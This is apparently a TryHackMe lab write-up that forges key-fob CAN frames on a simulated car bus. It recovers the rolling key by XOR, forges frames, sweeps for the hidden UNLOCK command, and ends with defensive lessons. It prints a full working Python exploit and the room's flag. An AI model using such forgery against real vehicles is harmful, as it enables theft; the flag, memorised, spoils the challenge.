---
tags:
  - tryhackme
  - automotive
  - can-bus
  - socketcand
  - reverse-engineering
  - rolling-code
  - ctf
date: 2026-10-29
target: 10.49.166.110
room: Phantom Fob
---

# TryHackMe Phantom Fob — Walkthrough (Education + Hacker Mindset)

> [!summary] Answer
> | Question | Answer |
> |---|---|
> | What is the flag? | `THM{C4r_H4cking_is_kind4_c00l}` |

> [!info] One-line story
> The "uncopyable" key fob authenticates every press with a rolling window code
> that is broadcast **in the clear** on the CAN bus. Sniff one frame, recover the
> window key, then forge the hidden `UNLOCK` command. The flag is literally
> broadcast back onto the bus as ASCII.

```mermaid
flowchart LR
    A[Recon 22 / 8080 / 29536] --> B[Instrument Cluster on :8080]
    B --> C[socketcand on :29536]
    C --> D[Sniff CAN frames]
    D --> E[Identify status 0x111]
    D --> F[Identify fob command 0x397]
    F --> G[Map frame bytes]
    G --> H[Recover rolling window key]
    H --> I[Forge HORN to prove forgery]
    I --> J[Sweep command byte 0x00-0xFF]
    J --> K[UNLOCK accepted]
    K --> L[/events + CAN 0x31E leak flag/]
```

---

## 0. The Mindset — Think Like the Attacker

Before touching a single tool, frame the problem the way an automotive security
researcher would:

1. **Trust boundaries are physical, not logical.** A car is a rolling network.
   Every ECU on the CAN bus can see every frame. There is no "client" and
   "server" in the web sense — only broadcasters and listeners.
2. **"Can't be copied" is a claim, not a proof.** A rolling code is only secure
   if the secret stays secret. The first question is always: *where does the
   rolling value come from, and who can see it?*
3. **Separate status from command.** Dashboards are mirrors. Making a dashboard
   display "UNLOCKED" proves nothing about the real vehicle state.
4. **One captured legitimate frame is often enough.** Authentication schemes
   frequently leak the key through algebra, not brute force.
5. **Move fast inside the window.** A rolling value has a lifetime. Capture,
   derive, and send inside the same window.

> [!tip] Hacker heuristic
> If a system says "rolling code", look for the code being broadcast somewhere.
> If it is broadcast in the clear, the authentication is already broken — you are
> just doing arithmetic.

---

## 1. Reconnaissance

```bash
nmap -Pn -sV --version-light -p 22,8080,29536 10.49.166.110
```

```text
PORT      STATE SERVICE   VERSION
22/tcp    open  ssh       OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux)
8080/tcp  open  http      Werkzeug httpd 3.1.8 (Python 3.12.3)
29536/tcp open  unknown
```

The third port is the interesting one. `29536/tcp` is the default port for
**socketcand**, a daemon that exposes a Linux SocketCAN interface over TCP. This
is the "plugged into the CAN bus" part of the room.

Nmap even fingerprints it:

```text
SF-Port29536-TCP: ... r(NULL,6,"<\x20hi\x20>") ...
```

That `< hi >` greeting is the socketcand handshake.

### The dashboard

```bash
curl -s http://10.49.166.110:8080/ -o cluster.html
```

The page is titled:

```html
<h1>Instrument Cluster — live CAN</h1>
```

It exposes four fob buttons — `LOCK`, `HORN`, `IMMOB_ARM`, `IMMOB_DISARM` — and
deliberately **no** `UNLOCK`. It also consumes a Server-Sent Events stream:

```javascript
const es = new EventSource('/events');
```

`/events` is useful for the whole engagement because it shows the vehicle's real
state and, eventually, the flag.

```bash
curl -sN http://10.49.166.110:8080/events | head -3
```

```text
data: {"locked": true, "immob": false, "horn": false, "speed": 6.71, "turn": 2, "fps": 92, "seen_ids": 10, "flag": null}
```

---

## 2. Education — What Is CAN Bus?

**CAN (Controller Area Network)** is a broadcast bus used inside vehicles. ECUs
(Engine Control Unit, Body Control Module, Door Lock ECU, Immobiliser ECU, …)
share two wires and exchange short frames.

A classic CAN frame looks like:

```text
CAN ID + DLC + DATA (usually 8 bytes)
```

Key properties:

- **Broadcast:** every node sees every frame.
- **No source address:** the CAN ID identifies the *message type*, not the sender.
- **Arbitration by ID:** lower IDs win when two nodes transmit at once.
- **No built-in encryption or authentication:** security must be added by the
  application, and it is frequently added badly.

In this lab the vehicle is simulated on a Linux virtual CAN interface, `vcan0`,
and socketcand exposes it over TCP on port `29536`.

### socketcand protocol

```text
server -> < hi >
client -> < open vcan0 >
server -> < ok >
client -> < rawmode >
server -> < ok >
```

Frames then stream as:

```text
< frame <ID> <seconds.useconds> <DATA> >
```

Example:

```text
< frame 397 1793285295.567 C50F83AAF3BA4CC2 >
```

Injection uses lowercase, space-separated hex:

```text
< send 397 8 c5 0f 83 aa f3 ba 4c c2 >
```

> [!warning] Gotcha
> No colons in the open command: `< open vcan0 >`, not `< open: vcan0 >`.

---

## 3. Get on the Bus and Learn the Traffic

A minimal Python listener is enough. Connect, switch to raw mode, and count the
CAN IDs over a few seconds.

Observed IDs and rates on this instance:

| ID | Approx. rate | Role |
|---|---|---|
| `0x1E5` | ~17/s | speed / wheel-related periodic frames |
| `0x48E` | ~17/s | periodic state/noise |
| `0x5A1` | ~16/s | fast rolling decoy |
| `0x313` | ~8/s | periodic decoy |
| `0x111` | ~4/s | **vehicle status** |
| `0x433` | ~4/s | periodic decoy |
| `0x20E` | ~4/s | periodic decoy |
| `0x3B1` | ~4/s | periodic decoy |
| `0x2E9` | ~2/s | **slow rolling window / seed** |
| `0x397` | per button press | **key-fob command frame** |

Two frames matter:

- `0x111` is the **status** frame.
- `0x397` appears only when a fob button is pressed. That is the **command**.

### Decode the status frame (`0x111`)

Captured payloads:

```text
01 01 00 A5 00 00 00 00
01 00 00 A5 00 00 00 00
```

```text
b0  doors       00 = unlocked, 01 = locked
b1  immobiliser 01 = armed
b2  horn        00 = off
b3  constant    0xA5
b4..b7           constant 00
```

> [!danger] Dead end worth understanding
> Injecting `0x111` with byte 0 = `00`:
>
> ```text
> < send 111 8 00 00 00 a5 00 00 00 00 >
> ```
>
> makes the web dashboard briefly display "UNLOCKED", because the dashboard is
> just another bus listener. The real Door Lock ECU does **not** treat `0x111`
> as a command, and no flag is released. **Status is not authority.**

---

## 4. Decode the Fob Frame (`0x397`)

Press each button and capture the resulting `0x397` frame. A typical capture:

```text
C5 0F 83 AA F3 BA 4C C2   <- LOCK
C5 0F 2D AB 46 EA 06 C2   <- HORN
C5 0F A6 AC 7F 94 CD C2   <- IMMOB_ARM
C5 0F 55 AD 49 6B F6 C2   <- IMMOB_DISARM
```

Constant bytes:

```text
b0 = C5
b1 = 0F
b7 = C2
```

The command mapping observed on this instance:

| Button | `b6` |
|---|---|
| LOCK | `0x4C` |
| HORN | `0x06` |
| IMMOB_ARM | `0xCD` |
| IMMOB_DISARM | `0xF6` |
| UNLOCK | hidden — not exposed by the UI |

`b3` increments by one per press:

```text
... AA, AB, AC, AD ...
```

So `b3` is the **rolling counter**. That leaves `b2`, `b4`, and `b5` as the
authentication material.

### The first wrong assumption (and why it matters)

It is tempting to treat `b4` as a static "window code" and just reuse it while
changing `b3` and `b6`. That fails. The reason is important: `b4` is **derived**
from the counter and the command.

The actual relation is:

```text
b4 = counter XOR command XOR key
b5 = window authenticator (constant inside one rolling window)
```

Where `key` is constant for the duration of a `0x2E9` window.

To see it, capture four different buttons **inside the same window**:

```text
WIN 0x84CDD6
C5 0F 5C F2 94 DB CD C2   b2=5C b3=F2 b4=94 b5=DB b6=CD
C5 0F 5C F3 AE DB F6 C2   b2=5C b3=F3 b4=AE b5=DB b6=F6
C5 0F 5C F4 13 DB 4C C2   b2=5C b3=F4 b4=13 b5=DB b6=4C
C5 0F 5C F5 58 DB 06 C2   b2=5C b3=F5 b4=58 b5=DB b6=06
```

Notice:

- `b2` stays `5C`.
- `b5` stays `DB`.
- `b3` increments `F2 → F3 → F4 → F5`.
- `b4` changes with both counter and command.

That is the whole trick. The rolling window supplies two bytes (`b2`, `b5`),
and `b4` is computed from the counter, command, and a window key.

---

## 5. Recover the Window Key from One Frame

From any valid fob frame in the current window:

```text
key = b2 XOR b5 XOR 0x2C
```

Equivalently:

```text
key = (b4 XOR b3) XOR b6
```

Both expressions produce the same value because the frame is self-consistent.

Worked example from the successful run:

```text
Captured LOCK frame: C5 0F F8 05 85 18 4C C2
b2 = F8
b3 = 05
b4 = 85
b5 = 18
b6 = 4C

key = b2 XOR b5 XOR 2C
    = F8 XOR 18 XOR 2C
    = CC

Check b4:
counter XOR command XOR key
= 05 XOR 4C XOR CC
= 85   ✓
```

Now we can mint a frame for **any** command and counter inside that window:

```text
b0 = C5
b1 = 0F
b2 = window byte A
b3 = new counter
b4 = b3 XOR command XOR key
b5 = window byte B
b6 = command
b7 = C2
```

### Which frame defines the window?

The window is defined by `0x2E9`, which updates once every ~0.5 seconds:

```text
49926200...  val=0x629249
CE566300...  val=0x6356CE   byte2: 62 -> 63
E48E6400...  val=0x648EE4   byte2: 63 -> 64
2B456500...  val=0x65452B   byte2: 64 -> 65
```

Inside one `0x2E9` value, the pair `(b2, b5)` is constant. That gives you a
~0.5 s window to capture a fob frame, derive the key, and send the forgery.

> [!tip] Operational note
> The network round-trip matters. Detect the **start** of a new `0x2E9` window,
> press a button immediately, capture the frame, and send the forged frame
> without delay. The included exploit does exactly that.

---

## 6. Validate Forgery with a Visible Command

Never jump straight to the hidden command. First prove you can forge something
whose effect you can see: **HORN**.

Capture a fresh `LOCK` frame, derive `key`, then send a forged `HORN` with the
next counter:

```text
captured: C5 0F F8 05 85 18 4C C2
key     : CC
counter : 06
command : 06 (HORN)
b4      : 06 XOR 06 XOR CC = CC
b5      : 18 (same window)
frame   : C5 0F F8 06 CC 18 06 C2
```

Send it:

```text
< send 397 8 c5 0f f8 06 cc 18 06 c2 >
```

The horn sounds and `/events` flips `"horn": true`. Forgery works.

> [!note] This is the pivotal moment
> At this point the "uncopyable" claim is dead. The remaining work is only
> enumeration, not cryptanalysis.

---

## 7. Sweep for the Hidden `UNLOCK` Command

The UI never exposes `UNLOCK`, so its command byte is unknown. But we can send
**valid** forged frames for every possible command byte while staying inside
one rolling window:

```text
for cmd in 0x00 .. 0xFF:
    counter = last_counter + 1 + cmd
    b4 = counter XOR cmd XOR key
    b5 = window authenticator
    send 397: C5 0F b2 counter b4 b5 cmd C2
```

All 256 frames are tiny and fit comfortably inside a 0.5 s window when sent over
one TCP connection.

In the successful run the sweep took **0.0004 seconds**, the doors unlocked, and
`/events` immediately returned:

```json
{"locked": false, "immob": false, "horn": true,
 "flag": "THM{C4r_H4cking_is_kind4_c00l}"}
```

---

## 8. The Flag

```text
THM{C4r_H4cking_is_kind4_c00l}
```

The flag is also broadcast on the bus as ASCII chunks on CAN ID `0x31E`:

```text
31E 00 54 48 4D 7B 43 34 72   ->  \x00THM{C4r
```

This is a nice detail for the report: the "secret" flag is not only exposed
through the web stream, it is literally transmitted in clear on the shared bus.

---

## 9. Full Working Exploit

```python
#!/usr/bin/env python3
import socket, time, json, re, threading, urllib.request

HOST = "10.49.166.110"
CAN_PORT = 29536
HTTP_PORT = 8080

state = {}
flag_hits = []


def sse_reader():
    try:
        r = urllib.request.urlopen(
            "http://%s:%d/events" % (HOST, HTTP_PORT), timeout=60
        )
        for line in r:
            line = line.decode(errors="replace").strip()
            if line.startswith("data: "):
                try:
                    j = json.loads(line[6:])
                    state.update(j)
                    if j.get("flag"):
                        flag_hits.append(j["flag"])
                except Exception:
                    pass
    except Exception:
        pass


def press(button):
    req = urllib.request.Request(
        "http://%s:%d/press" % (HOST, HTTP_PORT),
        data=json.dumps({"button": button}).encode(),
        headers={"Content-Type": "application/json"},
    )
    return urllib.request.urlopen(req, timeout=5).read().decode()


def bus_conn():
    for _ in range(15):
        try:
            s = socket.create_connection((HOST, CAN_PORT), timeout=8)
            s.settimeout(3)
            s.recv(1024)                                  # < hi >
            s.sendall(b"< open vcan0 >\n")
            s.recv(1024)                                  # < ok >
            s.sendall(b"< rawmode >\n")
            s.recv(1024)                                  # < ok >
            s.settimeout(0.02)
            return s
        except Exception:
            try:
                s.close()
            except Exception:
                pass
            time.sleep(0.5)
    raise SystemExit("cannot connect to socketcand")


s = bus_conn()
frames = []
buf = b""


def pump(seconds):
    global buf
    end = time.time() + seconds
    while time.time() < end:
        try:
            data = s.recv(65536)
        except socket.timeout:
            continue
        buf += data
        while b">" in buf:
            line, buf = buf.split(b">", 1)
            line = line.strip().lstrip(b"<").strip()
            m = re.match(
                rb"frame\s+([0-9A-Fa-f]+)\s+([\d.]+)\s+([0-9A-Fa-f]+)", line
            )
            if m:
                frames.append(
                    (
                        m.group(1).decode().upper(),
                        m.group(3).decode().upper(),
                        float(m.group(2)),
                    )
                )


def current_window():
    windows = [f for f in frames if f[0] == "2E9"]
    if not windows:
        return None
    p = bytes.fromhex(windows[-1][1])
    return p[0] | (p[1] << 8) | (p[2] << 16)


def send_many(payloads):
    blob = b"".join(
        ("< send 397 8 %s >\n" % " ".join("%02x" % b for b in data)).encode()
        for data in payloads
    )
    s.sendall(blob)


threading.Thread(target=sse_reader, daemon=True).start()
pump(0.6)

for attempt in range(10):
    if state.get("flag"):
        break

    # Wait for the start of a fresh 0x2E9 window
    w0 = current_window()
    t0 = time.time()
    while time.time() - t0 < 2:
        pump(0.01)
        if current_window() != w0:
            break

    # Press LOCK to get one valid fob frame inside this window
    n = len(frames)
    press("LOCK")
    fd = None
    t1 = time.time()
    while time.time() - t1 < 1.0:
        pump(0.005)
        c = [x[1] for x in frames[n:] if x[0] == "397"]
        if c:
            fd = c[-1]
            break
    if not fd:
        continue

    b = bytes.fromhex(fd)
    b2, b3, b4, b5, b6 = b[2], b[3], b[4], b[5], b[6]
    key = (b4 ^ b3) ^ b6

    # Forge every possible command inside the same window
    payloads = []
    for cmd in range(256):
        counter = (b3 + 1 + cmd) & 0xFF
        b4n = counter ^ cmd ^ key
        b5n = b2 ^ key ^ 0x2C
        payloads.append(
            bytes([0xC5, 0x0F, b2, counter, b4n, b5n, cmd, 0xC2])
        )

    send_many(payloads)
    pump(0.8)

    print(
        "attempt=%d window=%s key=%02X flag=%s"
        % (attempt, current_window(), key, state.get("flag"))
    )

print("FLAG:", state.get("flag"))
```

---

## 10. Hacker Mindset Notes

### What made this solvable

| Observation | Why it mattered |
|---|---|
| Fob frames appear only on button press | Isolated the command ID `0x397` immediately |
| `b3` increments by one | Identified the rolling counter |
| `b5` stays constant inside a window | Revealed the window authenticator |
| `b4 = counter XOR command XOR key` | Turned "authentication" into one XOR |
| `0x2E9` changes every ~0.5 s | Told us how long the key was valid |
| Status `0x111` is separate from command `0x397` | Avoided the dashboard-spoofing dead end |
| `/events` exposes real state | Gave a fast, reliable oracle |

### The key insight

The manufacturer believed the rolling code protected the command. In reality the
rolling code was **broadcast in the clear**, and the fob frame was a set of
equations that leaked the window key:

```text
key = b2 XOR b5 XOR 0x2C
b4  = counter XOR command XOR key
```

No brute force, no side channel, no key extraction. Just algebra.

### What a real attacker would do next

- Replay/forge `UNLOCK` and other hidden body-control commands.
- Enumerate other command bytes for windows, lights, trunk, immobiliser.
- Capture the `0x31E` flag frames passively for persistence.
- Check whether the fob counter accepts large jumps or replays after a window
  change.

---

## 11. Lessons Learned

> [!important] Defensive takeaways
> 1. **Never broadcast authentication material in the clear.** A rolling value
>    that every node can read is not a secret.
> 2. **Do not build authentication from reversible XOR with public values.**
>    If the receiver can recompute it from the frame, so can an attacker.
> 3. **Status frames are not commands.** Keep telemetry and actuation on separate,
>    authenticated paths.
> 4. **Bind commands to a cryptographic MAC and a freshness value**, not a
>    predictable 8-bit counter.
> 5. **Rate-limit and sequence-check command frames.** A 256-frame burst inside
>    one window should not be silently processed.
> 6. **Do not leak secrets onto the bus.** Printing the flag as ASCII on `0x31E`
>    is a dramatic demonstration of why bus data must be treated as public.

> [!tip] Reusable methodology
> 1. Find the status frame.
> 2. Find the command frame.
> 3. Press every available control and diff the frames.
> 4. Identify constants, counter, command, and authenticator.
> 5. Find the broadcast window that the authenticator depends on.
> 6. Recover the key algebraically from one frame.
> 7. Validate forgery on a harmless command (HORN).
> 8. Sweep the hidden command byte inside the same window.
> 9. Read the result from the real state oracle, not the dashboard.

---

## 12. Quick Reference

```bash
# Recon
nmap -Pn -sV --version-light -p 22,8080,29536 10.49.166.110

# Dashboard
curl -s http://10.49.166.110:8080/ -o cluster.html

# Real vehicle state / flag stream
curl -sN http://10.49.166.110:8080/events

# socketcand handshake
nc -nv 10.49.166.110 29536
# < open vcan0 >
# < rawmode >

# Key recovery
# key = b2 XOR b5 XOR 0x2C

# Forge a frame
# C5 0F b2 counter (counter XOR cmd XOR key) b5 cmd C2
```

| Item | Value |
|---|---|
| Target | `10.49.166.110` |
| Web dashboard | `http://10.49.166.110:8080/` |
| CAN/socketcand | `10.49.166.110:29536` |
| Status frame | `0x111` |
| Fob command frame | `0x397` |
| Rolling window frame | `0x2E9` |
| Flag leak frame | `0x31E` |
| Flag | `THM{C4r_H4cking_is_kind4_c00l}` |
